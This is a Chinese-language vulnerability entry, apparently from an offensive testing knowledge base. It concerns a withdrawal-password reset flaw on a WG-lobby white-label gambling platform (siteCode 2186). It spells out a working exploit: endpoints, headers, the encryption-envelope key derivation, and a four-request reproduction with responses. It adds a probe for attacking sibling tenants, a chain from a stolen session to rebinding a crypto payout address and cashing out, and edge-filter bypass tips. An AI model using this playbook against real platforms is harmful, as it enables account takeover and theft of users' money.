# WG-lobby 白标盘 siteCode=2186：modifyWithdrawPass 的 secondVerify（type=6 登录密码）不校验值 → 会话即可单方面重置提现密码

## 0. 一句话结论
`POST /hall/api/member/user/security/modifyWithdrawPass` 在该租户上有两个叠加缺陷：
1. **首设提现密码**不需要任何二次验证（不传 `secondVerify` 也成功）；
2. **已设密码后重置**时，即使按接口契约带上 `secondVerify:{"type":6,"loginPass":"<登录密码>"}`，服务端**不校验 loginPass 的值**——故意填错误登录密码同样返回 `code=1`，且新提现密码真实落库。

即：仅凭一个会员会话（**无需旧提现密码、无需正确登录密码**）就能单方面重置出金第二因子。

同接口在同族 siteCode=1579 上，错登录密码返回 `4021「登录密码错误」` —— 说明 2186 是**该租户版本缺失了这道校验**，而不是接口没有这个字段。

## 1. 前提
- 目标为 WG-lobby 系白标资金盘：`/hall/api/*` 网关、`siteCode` 区分租户、请求/响应 chipher 信封、rolldown/Vite 前端。
- 已持有**该 siteCode 的真实会员 session_key**（可从正常登录、`getFastLogin` 兑换链等取得；租户间不通用）。
- 请求头：
  - `siteCode: 2186`（必须与该租户后端一致的 siteCode）
  - `currency: PHP`（2186 户币种，写错会触发参数/币种相关错误）
  - `token: <session_key>`
  - `device: <设备 uuid>`
  - `x-version: 7.6.53`
  - `x-data-mode: chipher`
- 信封：`k2 = md5(session_key + uid)[:16]`，`AES-128-CBC`，明文 JSON → base64；响应用同一 key 解密。
- **代理陷阱**：本机有系统代理时 `requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则拿到代理页造成假 200（本类目标最常见误判）。
- 自控账号上操作；提现密码是出金链上的一次性因子，改完必须记录下来。

## 2. 复现（4 发，顺序固定）

### ① 首设提现密码：无任何二次验证
```
POST /hall/api/member/user/security/modifyWithdrawPass
headers: 上述会话头
body:   <envelope({"withdraw_pass":"864209"})>
```
```
HTTP 200 / 88B
{"code":1,"msg":"返回成功","data":{}}
```
注意体里既没有旧 pin，也没有 `secondVerify`。

### ② 核心：携带**错误的登录密码**仍然重置成功
```
POST /hall/api/member/user/security/modifyWithdrawPass
headers: 上述会话头
body:   <envelope({"withdraw_pass":"951753",
                   "secondVerify":{"type":6,"loginPass":"WrongPass1!"}})>   # 故意错误
```
```
HTTP 200 / 88B
{"code":1,"msg":"返回成功","data":{}}
```
`type:6` 表示“登录密码”类二次验证；服务端字段收下了，但**没有比对值**。

### ③ 位移证明：新 pin 真实生效并签发 withdrawalUUID
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope({"withdrawalPassword":"951753"})>
```
```
HTTP 200 / 152B
{"code":1,"data":{"key":"<WITHDRAWAL_UUID>"}}
```

### ④ 反证：旧 pin 已失效
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope({"withdrawalPassword":"753159"})>   # 旧 pin
```
```
HTTP 200 / 96B
{"errorCode":4105423,"code":423,"msg":"提现密码错误，请重新输入"}
```
③+④ 合起来排除了“请求被忽略/接口空实现返回成功”。

## 3. 判据（必须三条同时成立）
| # | 观测 | 结论 |
|---|---|---|
| 1 | ② 带错误 `loginPass` 仍 `code=1` | 二次验证值未被校验 |
| 2 | ③ 新 pin 能换出 `data.key`（UUID） | 新密码已落库并可用于出金链路 |
| 3 | ④ 旧 pin 返回 `423/4105423` | 旧因子确实被替换，不是假 200 |

只有 ①② 成功不能定性——必须做 ③④。

## 4. 跨租户对照（判型关键）
| siteCode | 同请求（错 `loginPass`） | 含义 |
|---|---|---|
| **2186** | `code=1` 重置成功 | 缺失 secondVerify 校验（本条） |
| 1579 | `4021「登录密码错误」` | 该校验存在，同一手法不成立 |

> 打同族租户时先做这一发：回 4021 就别继续投入；回 code=1 才按本条推进。

## 5. 与既有条目的关系
- kb `wg-lobby-modifywithdrawpass-no-old-pin-verifywithdrawpass-fa`（id=836，siteCode=1619）证明的是**不校验旧提现密码 + verifyWithdrawPass fail-open**，并把“已绑定二次验证因子的账号 / secondVerify 形态”列为未测。
- 本条补齐这块空白：**`secondVerify.loginPass` 的值本身不被校验**，并给出 1579（4021）反向对照与 2186 新租户证据。两条互补，不互相替代。

## 6. 影响链
2186 户的 cashV3 无 PAGCOR/KYC 闸门（密码即出金门槛），因此：
会话泄露 → `modifyWithdrawPass` 重置 pin（本条）→ `verifyWithdrawalPasswordV2` 取 UUID → `bindCrypto` 改绑自有出金地址 → `cashV3` 提现。
**旧 pin 与登录密码都不再是门槛**，账户有余额即可完成出金。

## 7. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `1001` / 未登录 / data 空 | k2 算错（必须 `md5(session_key+uid)[:16]`）、`token` 与 `uid` 不匹配、`x-version` 缺 |
| 返回 88B 但 `code≠1` | 字段名错：正文键是 `withdraw_pass`（下划线）；`secondVerify` 是对象 |
| ② 回 4021 | 该租户保留了 secondVerify 校验（对照 1579 行为）；不是本条目标 |
| ② 成功但 ③ 换不出 UUID | 币种头错（2186=PHP）或 `siteCode` 打到了别的租户 |
| ② 成功但 ④ 旧 pin 仍可用 | 请求被边缘拦（假 200/极短体）；试路径尾部 `%0a`、确认 `x-version` |
| 假 200 / 代理页 | 走了系统代理：`trust_env=False` / `--noproxy '*'` |

## 8. 边界
- 只在 siteCode=2186 实测；同族其它租户需自行复测（判型方法见第 4 节）。
- 只改一次、不自回滚；自控账号，避免影响真实用户余额与出金状态。